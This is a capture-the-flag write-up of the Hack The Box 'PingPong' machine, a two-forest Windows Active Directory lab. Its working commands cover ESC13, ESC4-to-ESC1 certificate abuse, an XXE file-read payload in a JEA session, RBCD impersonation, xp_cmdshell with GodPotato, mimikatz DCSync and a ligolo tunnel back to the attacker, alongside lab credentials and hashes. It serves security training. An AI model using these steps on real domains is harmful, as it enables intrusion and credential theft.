---
layout: post
type: writeup
title: "PingPong [HTB]"
tab_title: "PingPong Wr1teup"
permalink: /writeups/htb/pingpong
icon: /writeups/htb/pingpong/images/lab-icon.png
difficulty: insane
os: Windows
link: https://app.hackthebox.com/machines/PingPong
review: "Two forests, ping.htb and pong.htb, connected by a bidirectional trust. Kerberos-only authentication, ESC13, pivoting, group scope manipulation, file access through a restricted JEA endpoint, resource-based constrained delegation, MSSQL access with administrative privileges, DCSync, and exploiting ESC4 to create an ESC1 scenario -> all packed into one insane-level PingPong machine."
back_links:
    - name: "~/writeups/htb"
      url: /writeups/htb
    - name: '~/writeups'
      url: /writeups
date: 26.11.22
---

<h2 class="highlight_h2">Attack Path</h2>

<div class="path">
    <div class="node">Obtain WinRM Access to DC1 via ESC13</div>
    <div class="node">Pivot into the Hidden Network</div>
    <div class="node">Modify Group Scope. Compromise Pong_gMSA$</div>
    <div class="node">Escape JEA Restrictions via XML</div>
    <div class="node">Exploit XXE. Discover a Password in History</div>
    <div class="node">Abuse RBCD on the MSSQL Service</div>
    <div class="node">Gain MSSQL Admin Access. Take Over PONG.HTB</div>
    <div class="node">Perform DCSync. Obtain R.Martinelli's aes256 key</div>
    <div class="node">From ESC4 to ESC1. Take Over the PING.HTB Domain</div>
</div>

---
<span class="highlight_info">[+] initial creds -> c.roberts / AssumedBreach123</span>

<h2 class="highlight_h2">~> R3conna1ss@nce</h2>
---

<span class="highlight_tools">nmap</span> found 21 open ports, indicating that we are dealing with a domain controller:

```powershell
nmap $IP -p- -sC -sV --min-rate=5000 -oN nmap.scan
#...
PORT      STATE SERVICE       VERSION 
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-13 00:04:23Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: ping.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING 
| Not valid before: 2026-04-20T18:54:50
|_Not valid after:  2106-04-20T18:54:50
|_ssl-date: TLS randomness does not represent time
445/tcp   open  microsoft-ds 
464/tcp   open  kpasswd5 
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: ping.htb, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
| Not valid before: 2026-04-20T18:54:50
|_Not valid after:  2106-04-20T18:54:50
2179/tcp  open  vmrdp
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: ping.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
| Not valid before: 2026-04-20T18:54:50
|_Not valid after:  2106-04-20T18:54:50
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: ping.htb, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
| Not valid before: 2026-04-20T18:54:50
|_Not valid after:  2106-04-20T18:54:50
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49670/tcp open  msrpc         Microsoft Windows RPC
51330/tcp open  msrpc         Microsoft Windows RPC
57058/tcp open  msrpc         Microsoft Windows RPC
57192/tcp open  msrpc         Microsoft Windows RPC
57199/tcp open  msrpc         Microsoft Windows RPC
64256/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
Service Info: Host: DC1; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-11-13T00:05:16
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_clock-skew: 7h59m51s
```

Key findings:

<span class="highlight_key">~> Domain Name: ping.htb</span>

<span class="highlight_key">~> NETBIOS Name: DC1</span>

<span class="highlight_key">~> Clock Skew: +7h</span>

<h2 class="highlight_h2">~$ Pr3p@re_tH3_Env1r0nm3nt</h2>
---

### 1) Add a hostname-to-IP mapping to `/etc/hosts`:

```bash
10.129.245.56   dc1.ping.htb ping.htb
```

### 2) Synchronize the system clock:

```bash
sudo timedatectl set-ntp false
sudo ntpdate -u dc1.ping.htb
```

<h2 class="highlight_h2">~$ 0nly_K3rber0s</h2>
---

`STATUS_NOT_SUPPORTED` and `NTLM:False` in the output suggest that NTLM authentication is disabled on the target, requiring us to use Kerberos instead.

![alt text](images/nxc-no-ntlm.png)

At this point, we need to obtain a TGT to interact with <span class="highlight_server">DC1</span>.

Request a TGT using <span class="highlight_tools">getTGT.py</span>:

```bash
getTGT.py 'ping.htb'/'c.roberts':'AssumedBreach123' -dc-ip dc1.ping.htb
```

Set the `KRB5CCNAME` environment variable to point to the ticket file:
```bash
export KRB5CCNAME=$(pwd)/c.roberts.ccache
```

<h2 class="highlight_h2">~$ S3arch_f0r_iNt3rest1ng</h2>
---

Checking SMB Shares:
```bash
nxc smb dc1.ping.htb --use-kcache --shares
```

nothing interesting :/ 

Next, let's take a look at the DNS records retrieved from <span class="highlight_server">DC1</span> using <span class="highlight_tools">bloodyAD</span>:
```bash
bloodyAD -d ping.htb -u 'c.roberts' -k -i $IP --host dc1.ping.htb get dnsdump
```

We can see another IP address associated with the domain controller:
```bash
recordName: dc1.ping.htb
A: 10.129.245.56; 192.168.2.1
```

<span class="highlight_info">[!] DC1's IP Addresses: 10.129.245.56 && 192.168.2.1</span>

This suggests that <span class="highlight_server">DC1</span> has two network interfaces. Let's keep this in mind.

Next, let's enumerate the Active Directory environment using <span class="highlight_tools">rusthound-ce</span>:
```bash
rusthound-ce -u 'c.roberts' -k -f dc1.ping.htb  -d ping.htb -i $IP -z -c All
```

One particularly interesting finding is that the <span class="highlight_domain">ping.htb</span> forest has a bidirectional trust relationship with <span class="highlight_domain">pong.htb</span>:

![alt text](images/bidirectional-trust.png) 

<span class="highlight_info">[!] Bidirectional Trust between PING.HTB and PONG.HTB</span>

A bidirectional forest trust allows authentication requests to flow between the two forests in both directions. This means that users from <span class="highlight_domain">ping.htb</span> may be able to access resources in <span class="highlight_domain">pong.htb</span>, and vice versa.

<h2 class="highlight_h2">~$ Wh4t_4bou1_ADCS ???</h2>
---

<span class="highlight_server">DC1</span>  has Active Directory Certificate Services (AD CS) installed. Let's check whether there are any vulnerable certificate templates:

```bash
certipy find -u 'c.roberts' -no-pass -k  -enabled  -target dc1.ping.htb -dc-ip $IP -vulnerable -stdout
```

The scan identified an interesting template:

```bash
Certificate Templates
  0
    Template Name                       : TemporaryWinRM
    Display Name                        : Temporary WinRM
    Certificate Authorities             : ping-DC1-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
  # ...
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False 
  #....
    Issuance Policies                   : 1.3.6.1.4.1.311.21.8.5808481.4086498.12600997.2067446.8927163.214.489503.1996623
    Linked Groups                       : CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb
    Permissions
        Enrollment Permissions
        Enrollment Rights               : PING.HTB\Domain Admins
                                          PING.HTB\Domain Users
                                          PING.HTB\Enterprise Admins
  #...
    [!] Vulnerabilities
      ESC13                             : Template allows client authentication and issuance policy is linked to group 'CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb'.
```

As shown above, this template includes an issuance policy OID linked to the `TempWinRMAccess` group.


<h2 class="highlight_h2">~$ ESC13: 0bt@iN W1nRM Acc3s$ on DC1</h2>
---


<p class="highlight_term">ESC13 (Issuance Policy with a Privileged Group Linked) -> an AD CS misconfiguration that can be exploited to obtain additional group privileges through certificate based authentication. When a certificate issued from a vulnerable template is used for PKINIT, the KDC can add the SID of the group linked to the certificate's issuance policy to the resulting TGT's PAC.</p>


1) Request a certificate using the vulnerable template:
```bash
certipy req -u 'c.roberts' -no-pass -k -target-ip $IP -ca 'ping-DC1-CA' -target dc1.ping.htb -dc-ip $IP -dc-host $IP -template TemporaryWINRM
```

2) Authenticate using the issued certificate via PKINIT:
```bash
certipy auth -pfx ./c.roberts.pfx -dc-ip $IP
```

As a result, the TGT obtained for <span class="highlight_username">c.roberts</span> contains the SID of the `TempWinRMAccess` group in its PAC, granting the account the group's associated privileges for the Kerberos session.

Since this group provides the necessary permissions to access winrm on <span class="highlight_server">DC1</span>, we can connect to the dc using <span class="highlight_tools">evil-winrm</span>:

```bash
evil-winrm -i dc1.ping.htb -r PING.HTB
```

<span class="highlight_info">[+] Access to the DC</span>

<h2 class="highlight_h2">~$ P1V0t_inT0_tH3_H1ddeN_N3tW0rK</h2>

---

Previously, the DNS dump revealed a second IP address associated with <span class="highlight_server">DC1</span>.

The `ipconfig /all` output provided some additional info:
![alt text](images/ipconfig.png)

As we can see, two DNS servers are configured -> <span class="highlight_server">DC1</span> itself and another server at 192.168.2.2.

Let's enumerate the internal network to identify any reachable hosts:
```powershell
2..254 | % {ping -n 1 -w 100 192.168.2.$_ | Select-String ttl}
```

The scan revealed only one responsive host:

```powershell
Reply from 192.168.2.2: bytes=32 time<1ms TTL=128
```

Based on the TTL value, the host is likely running Windows (as expected). 

I also noticed some JEA-related files in <span class="highlight_filename">C:\ProgramData\JEA</span> More on that later.

<span class="highlight_info">[?] C:\ProgramData\JEA\JEA.pssc [?]</span>


![alt text](images/pong_gmsa-dc1.png)

<span class="highlight_info">[?] Pong_gMSA$ account discovered [?]</span>


Next, I transferred the <span class="highlight_tools">ligolo-agent</span> to <span class="highlight_server">DC1</span> and launched it in the background:

```bash
Start-Process -FilePath "C:\Users\C.Roberts\Documents\agent.exe" -ArgumentList "-connect", "<IP>:11601", "-ignore-cert"
```

The agent successfully connected to ligolo proxy running on my host.

the `autoroute` command added a route to the internal network and established the tunnel:

![alt text](images/autoroute-ligolo.png)

<h2 class="highlight_h2">~$ DC2.PONG.HTB</h2>

---

Let's take a look at the second host, which is not directly accessible from the external network.

```bash
nmap 192.168.2.2 -sC -sV -oN nmap.scan-192.168.2.2
```

```powershell
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-13 02:59:29Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: pong.htb, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
1433/tcp open  ms-sql-s      Microsoft SQL Server 2022 16.00.1000.00; RTM
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-11-12T23:54:25
|_Not valid after:  2056-11-12T23:54:25
|_ssl-date: 2026-11-13T02:59:57+00:00; 0s from scanner time.
| ms-sql-info: 
|   192.168.2.2:1433: 
|     Version: 
|       name: Microsoft SQL Server 2022 RTM
|       number: 16.00.1000.00
|       Product: Microsoft SQL Server 2022
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 1433
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: pong.htb, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: DC2; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-11-13T02:27:38
|_  start_date: N/A
|_nbstat: NetBIOS name: DC2, NetBIOS user: <unknown>, NetBIOS MAC: 00:15:5d:16:86:02 (Microsoft)
```

<span class="highlight_key">Domain Name: pong.htb</span>

<span class="highlight_key">NETBIOS Name: DC2</span>

<span class="highlight_key">MSSQL service is running</span>


Since <span class="highlight_domain">ping.htb</span> and <span class="highlight_domain">pong.htb</span> have bidirectional forest trust relationship, we can use our existing Kerberos creds to enum the second forest:
```bash
rusthound-ce -u 'c.roberts' -k -f dc2.pong.htb  -d pong.htb -i 192.168.2.2 -z -c All
```

<h2 class="highlight_h2">~$ B3c0me_Pong_gMSA$</h2>
---

Several findings point toward an interesting account in the <span class="highlight_domain">pong.htb</span> domain: <span class="highlight_computer">Pong_gMSA$</span>. 
We already noticed a directory associated with it on <span class="highlight_server">DC1</span>, and, as we'll see below, <span class="highlight_tools">Bloodhound</span> reveals an attack path from <span class="highlight_username">c.roberts</span> to this gMSA account.

Description of <span class="highlight_computer">Pong_gMSA$</span>:

![alt text](images/pong-gmsa-desc.png)

```bash
Description:  JEA Enabled gMSA on DC1
```
 
That's pretty interesting) It also make sense considering the JEA-related files we discovered in the ProgramData directory on <span class="highlight_server">DC1</span>.

let's take a closer look at the group memberships and permissions.

<span class="highlight_username">c.roberts</span> is a member of the <span class="highlight_">IT</span> group in the <span class="highlight_domain">ping.htb</span> domain. The <span class="highlight_">IT@PING.HTB</span> group have ownership of the group <span class="highlight_">GMSA MANAGERS@PONG.HTB</span>. 
Members of <span class="highlight_">GMSA Managers</span> have the <span class="highlight_s">ReadGMSAPassword</span> permission, which allows them to retrieve the managed password of the gMSA.

![alt text](images/roberts-pong_gmsa-chain.png)

Before proceeding, let's take a moment to review group scopes in Active Directory.

<h3 class="highlight_h3">### Gr0up$</h3>

AD groups can have one of these three scopes:

<span class="highlight_">~> Global</span>: 

Global groups can contain user and computer accounts, as well as other global groups, from the same domain. They can be granted permissions to resources in any domain, including trusted domains.

<span class="highlight_">~> Universal</span>: 

Universal groups can contain accounts, global groups, and other universal groups from any domain within the same forest. They can be used to assign permissions across the entire forest.

<span class="highlight_">~> Domain Local</span>:

Domain Local groups can contain accounts and groups from other domains and trusted forests. They are typically used to assign permissions to resources within their own domain.


Now we can continue.

Bloodhound showed that the <span class="highlight_">GMSA Managers</span> group has Global scope.

Before making any changes, let's request a Kerberos service ticket for the LDAP service on <span class="highlight_server">DC2</span>:
```bash
kvno  ldap/DC2.PONG.HTB
```

Since <span class="highlight_username">c.roberts</span> belongs to the <span class="highlight_domain">ping.htb</span>, we cannot add a group from another forest to a Global or Universal group in <span class="highlight_domain">pong.htb</span>. To allow cross-forest group membership, the target group must have Domain Local scope.

However, we cannot change the group scope directly from Global to Domain Local. According to the <a class="highlight_link">[official Microsoft documentation](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups#group-scope)</a>, this transition must be performed in two steps: Global -> Universal -> Domain Local.


Here are the corresponding groupType values:
 

| groupType (Decimal) | Hex        | Group Type            | Scope        |
| ------------------- | ---------- | --------------------- | ------------ |
| -2147483646         | 0x80000002 | Global Security       | Global       |
| -2147483644         | 0x80000004 | Domain Local Security | Domain Local |
| -2147483640         | 0x80000008 | Universal Security    | Universal    |


As the owner of the <span class="highlight_">GMSA Managers</span> group, we can modify its DACL and grant additional permissions to other users or groups.

For example, let's grant the IT group from <span class="highlight_domain">ping.htb</span> <span class="highlight_s">GenericAll</span> rights over <span class="highlight_">GMSA Managers</span>:

```bash
bloodyAD -d pong.htb -u 'c.roberts' -k -i 192.168.2.2 --host dc2.pong.htb add genericAll 'S-1-5-21-2410575906-3092493790-2123333151-1104' 'S-1-5-21-750635624-2058721901-1932338391-2618' 
``` 

Next, we need to change the scope of <span class="highlight_">GMSA Managers</span> from Global to Domain Local. As mentioned above, this requires an intermediate transition to Universal:

```bash
bloodyAD -d pong.htb -u 'c.roberts' -k -i 192.168.2.2 --host dc2.pong.htb set object 'CN=gMSA Managers,CN=Users,DC=pong,DC=htb' 'groupType' -v  '-2147483640'

bloodyAD -d pong.htb -u 'c.roberts' -k -i 192.168.2.2 --host dc2.pong.htb set object 'CN=gMSA Managers,CN=Users,DC=pong,DC=htb' 'groupType' -v  '-2147483644'
```

Now we can add the <span class="highlight_">IT</span> group from <span class="highlight_domain">ping.htb</span> as a member of <span class="highlight_">GMSA Managers</span>:
```bash
bloodyAD -d pong.htb -u 'c.roberts' -k -i 192.168.2.2 --host dc2.pong.htb add groupMember 'S-1-5-21-2410575906-3092493790-2123333151-1104' 'S-1-5-21-750635624-2058721901-1932338391-2618'
```

Finally, we can use <span class="highlight_tools">netexec</span> to retrieve the managed password hash of <span class="highlight_computer">Pong_gMSA$</span>:

```bash
nxc ldap dc2.pong.htb --use-kcache --gmsa  
```

![alt text](images/gmsa_pass.png)

<span class="highlight_info">[+] Pong_gMSA$ : 725f29ca3b45942c57a4e8576532f0262c55edfdce59bdcd4b411f4566ea1aa6 (aes256) </span>


Get TGT:

```bash
getTGT.py 'pong.htb'/'Pong_gMSA$' -aesKey 725f29ca3b45942c57a4e8576532f0262c55edfdce59bdcd4b411f4566ea1aa6 -dc-ip 192.168.2.2
```


<h2 class="highlight_h2">~$ Ju$t_eN0ugH_ADm1nis1r@ti0n</h2>


Earlier, I've mentioned about one finding within <span class="highlight_filename">ProgramData</span> directory. So, It is time to discuss it.
![alt text](images/jea-file.png)

The file in question is <span class="highlight_filename">C:/ProgramData/JEA/JEA.pssc</span>.

![alt text](images/pong-gmsa-desc.png)

First, What is JEA?

<p class="highlight_term">Just Enough Administration (JEA) is a PowerShell security feature that follows the principle of least privilege by restricting which commands and operations users can perform in a session.</p>

JEA.pssc file's content:
```bash
@{

# Version number of the schema used for this document
SchemaVersion = '2.0.0.0'

# ID used to uniquely identify this document
GUID = 'e26939b6-819a-496e-be9a-dfb45427c765'

# ConfigurationName = 'restricted'

# Author of this document
Author = 'Administrator'

# Session type defaults to apply for this session configuration. Can be 'RestrictedRemoteServer' (recommended), 'Empty', or 'Default'
SessionType = 'RestrictedRemoteServer'
LanguageMode = 'ConstrainedLanguage'
}
```

A few settings are particularly interesting:

<span class="highlight_">~> SessionType</span>: RestrictedRemoteServer (sets NoLanguage mode by default and restricts the available commands to a predefined set)

<span class="highlight_">~> LanguageMode</span>: ConstrainedLanguage (overrides the default NoLanguage mode)

<span class="highlight_">~> ConfigurationName</span>: restricted (commented out; however, the endpoint itself is registered under this name, as we'll see when connecting)

To connect to the JEA endpoint, we can use pwsh with the installed <span class="highlight_">PSWSMan</span> module:

```powershell
> Enable-PSWSMan -Force

> Enter-PSSession -ComputerName DC1.PING.HTB -ConfigurationName restricted -Authentication Kerberos
```

![alt text](images/jea-connect.png)

As we can see, the session exposes only a very limited set of commands (as in NoLanguage mode):
```powershell
Name          
----          
Clear-Host    
Exit-PSSession
Get-Command   
Get-FormatData
Get-Help      
Measure-Object
Out-Default   
Select-Object
```

At first glance, there isn't much we can do with these commands.

Let's verify the current language mode:

```powershell
[DC1.PING.HTB]: PS> $ExecutionContext.SessionState.LanguageMode                                                     
ConstrainedLanguage
```

As expected, we're running in <span class="highlight_">ConstrainedLanguage</span> mode.

If we see <a class="highlight_link" href="https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_language_modes?view=powershell-7.6#constrainedlanguage-mode">official documentation</a>, we can notice that the <span class="highlight_">ConstratinedLanguage</span> mode allows us to use all cmdlets (this is not a case =) ), but restricts access to certain .NET types and methods. 

Interestingly, the `[xml]` type is among the allowed types.

The xml parser successfully resolves the external entity and returns the contents of the local file:
```powershell
> $xml = [System.Xml.XmlDocument]::new()
> $xml.LoadXml('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/ProgramData/JEA/JEA.pssc">]><root>&xxe;</root>')
> $xml.root
```

![alt text](images/xxe.png)


The following payload reads the PowerShell command history of the <span class="highlight_computer">Pong_gMSA$</span> account:

```powershell
> $xml.LoadXml('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Users/Pong_gMSA$/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt">]><root>&xxe;</root>')
```
The history file reveals another set of credentials:

![alt text](images/carlssen-creds.png)

<span class="highlight_info">[+] c.carlssen : A()DUJ!@414</span>



<h2 class="highlight_h2">~$ GenericWrite on SVC_SQL service account</h2>

The <span class="highlight_">IT SERVICE ADMINS</span> group has <span class="highlight_s">GenericWrite</span> rights over three accounts: <span class="highlight_username">svc_sql</span>, <span class="highlight_username">svc_ldap</span>, and <span class="highlight_username">svc_print</span>.

![alt text](images/carlssen-bloodhound.png)

<span class="highlight_server">DC2</span> is running an MSSQL service, and the <span class="highlight_username">svc_sql</span> account is configured as its service account.

![alt text](images/path-to-dc2.png)

Let's obtain a TGT for <span class="highlight_username">c.carlssen</span>:
```bash
getTGT.py 'PONG.htb'/'c.carlssen':'A()DUJ!@414' -dc-ip 192.168.2.2
```

The <span class="highlight_username">c.carlssen</span> account can also access <span class="highlight_server">DC2</span> via WinRM.

<span class="highlight_info">[+] C:/Users/C.Carlssen/Desktop/user.txt</span>

<h2 class="highlight_h2">~$ RBCD, S4U2Proxy</h2>

We already have control over the <span class="highlight_computer">Pong_gMSA$</span> account. We can use it as the security principal allowed to delegate to services running under <span class="highlight_username">svc_sql</span>.

Let's configure Resource-Based Constrained Delegation (RBCD) on the <span class="highlight_username">svc_sql</span> account. This will allow <span class="highlight_computer">Pong_gMSA$</span> to request service tickets for services associated with <span class="highlight_username">svc_sql</span> on behalf of other users:

```bash
bloodyAD -d pong.htb -u 'c.carlssen' -k -i 192.168.2.2 --host dc2.pong.htb add rbcd svc_sql 'Pong_gMSA$'
```
![alt text](images/rbcd.png)

BloodHound revealed the <span class="highlight_">DATABASE ADMINS</span> group. Its members, <span class="highlight_username">p.reiner</span> and <span class="highlight_username">c.adam</span>, are potential targets for impersonation, as they may have administrative privileges in MSSQL:

![alt text](images/db-admins.png)

Let's try to impersonate <span class="highlight_username">p.reiner</span> and request a TGS for the MSSQL service using S4U2Proxy:

```bash
getST.py -k -no-pass 'pong.htb/Pong_gMSA$' -impersonate p.reiner -spn mssqlsvc/dc2.pong.htb -dc-ip 192.168.2.2
```

![alt text](images/success-mssql-st.png)

Now, we can use the resulting service ticket to authenticate to MSSQL as <span class="highlight_username">p.reiner</span>:

```bash
mssqlclient.py -k -no-pass 'p.reiner'@dc2.pong.htb
```

![alt text](images/mssql.png)

<h2 class="highlight_h2">~$ Add C.Carlssen to Local Admins on DC2</h2>

we can verify whether this account has the sysadmin role:
```sql
select is_srvrolemember('sysadmin');
```

The query returns 1, confirming that <span class="highlight_username">p.reiner</span> is a member of the SQL Server sysadmin fixed server role.

xp_cmdshell is disabled, so we can enable it using the following command in <span class="highlight_tools">mssqlclient.py</span>:

```bash
enable_xp_cmdshell
```

OS commands are executed under the <span class="highlight_username">svc_sql</span> account:
```sql
exec xp_cmdshell 'whoami'
output         
------------   
pong\svc_sql   
NULL           
```

Check its privileges:
`exec xp_cmdshell 'whoami /all'`

![alt text](images/seimpersonate.png)

<span class="highlight_s">SeImpersonatePrivilege</span> is enabled.

We can now use GodPotato to escalate our privileges. From <span class="highlight_username">c.carlssen</span>'s WinRM session on DC2, upload GodPotato-NET4.exe to <span class="highlight_filename">C:\ProgramData</span>.

Then, execute the following command through xp_cmdshell to add <span class="highlight_username">c.carlssen</span> to the built-in Administrators group:

```bash
exec xp_cmdshell 'C:\ProgramData\GodPotato-NET4.exe -cmd "cmd /c net localgroup Administrators c.carlssen /add"'
```

Reconnect to DC2 via WinRM to obtain a session with the updated group membership. 
And now, <span class="highlight_username">c.carlssen</span> is a member of the local Administrators group:

![alt text](images/carlssen-admin.png)


<h2 class="highlight_h2">~$ Wh@t'$_N3X1</h2>

BloodHound revealed the following attack path involving <span class="highlight_username">pong\r.martinelli</span> and the <span class="highlight_domain">PING.HTB</span> forest:

![alt text](images/1.png)

As shown above, <span class="highlight_username">r.martinelli</span> is a member of the <span class="highlight_">CA MANAGERS</span> group in the <span class="highlight_domain">PING.HTB</span> domain. This group has permissions that allow us to perform an ESC4 attack on a certificate template (the `ADCSESC4` path in BloodHound).

First, we need to obtain the aes256 Kerberos key for <span class="highlight_username">r.martinelli</span>.

<h2 class="highlight_h2">~$ DC$ync</h2>

Since <span class="highlight_username">c.carlssen</span> is now a member of the local Administrators group on <span class="highlight_server">DC2</span>, we can perform a DCSync attack using <span class="highlight_tools">mimikatz</span>:

```bash
mimikatz.exe "lsadump::dcsync /user:pong\r.martinelli" "exit"
```
Output:
```bash
aes256_hmac       (4096) : 61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98
```

<span class="highlight_info">[+] r.martinelli : 61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98</span>

Let's request a TGT using this key:
```bash
getTGT.py 'PONG.htb'/'r.martinelli' -aesKey 61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98 -dc-ip 192.168.2.2
```
Additionally, we need to request a service ticket  for the ldap service on <span class="highlight_server">DC1</span> in the other forest:
```bash
kvno ldap/DC1.PING.HTB
```

<span class="highlight_username">r.martinelli</span> has <span class="highlight_s">WriteOwner</span> and <span class="highlight_s">WriteDacl</span> permissions over the <span class="highlight_">SmartCardAuthentication</span> certificate template:

![alt text](images/ca-managers.png)

As a <span class="highlight_tools">bloodhoud</span> revealed, we can use these permissions to escalate our privileges in the <span class="highlight_domain">ping.htb</span> forest by performing an <span class="highlight_">ESC4</span> attack.


<h2 class="highlight_h2">~$ ESC4: Vulnerable Certificate Template Access Control</h2>

<span class="highlight_term">An ESC4 attack is possible when a principal has excessive permissions over a certificate template. These permissions allow us to modify the template's configuration and make it vulnerable to another AD CS attack, such as ESC1.</span>

The attack relies on having overly permissive access rights on a certificate template. We can abuse these permissions to modify the template's properties and turn it into an ESC1 vulnerable template.

ESC1 allows us to request a certificate for a user specified in the Subject Alternative Name (SAN).

Using <span class="highlight_tools">bloodyAD</span>, let's grant the <span class="highlight_">Authenticated Users</span> group <span class="highlight_s">GenericAll</span> permissions over this certificate template:
```bash
bloodyAD  -d pong.htb -u 'r.martinelli' -k -i 192.168.2.1 --host dc1.ping.htb add GenericAll "CN=SMARTCARDAUTHENTICATION,CN=CERTIFICATE TEMPLATES,CN=PUBLIC KEY SERVICES,CN=SERVICES,CN=CONFIGURATION,DC=PING,DC=HTB" "S-1-5-11"
```

Next, using <span class="highlight_username">c.roberts</span>'s TGT, let's rewrite the template's configuration to make it vulnerable to ESC1:
```bash
certipy template -u 'c.roberts@ping.htb' -no-pass -k -dc-ip 192.168.2.1 -target dc1.ping.htb -template SmartcardAuthentication -write-default-configuration
```
![alt text](images/certipy-1.png)

Next, request a certificate for administrator:
```bash
certipy req -u 'c.roberts' -no-pass -k  -ca 'ping-DC1-CA' -target dc1.ping.htb -dc-ip 10.129.245.56 -dc-host 10.129.245.56 -template SmartcardAuthentication -upn 'administrator@ping.htb' -sid S-1-5-21-750635624-2058721901-1932338391-500
```
Finally, obtain a TGT:
```bash
certipy auth -pfx ./administrator.pfx -dc-ip 192.168.2.1
```
![alt text](images/certipy-2.png)


<span class="highlight_info">[+] C:\Users\Administrator\Desktop\root.txt</span>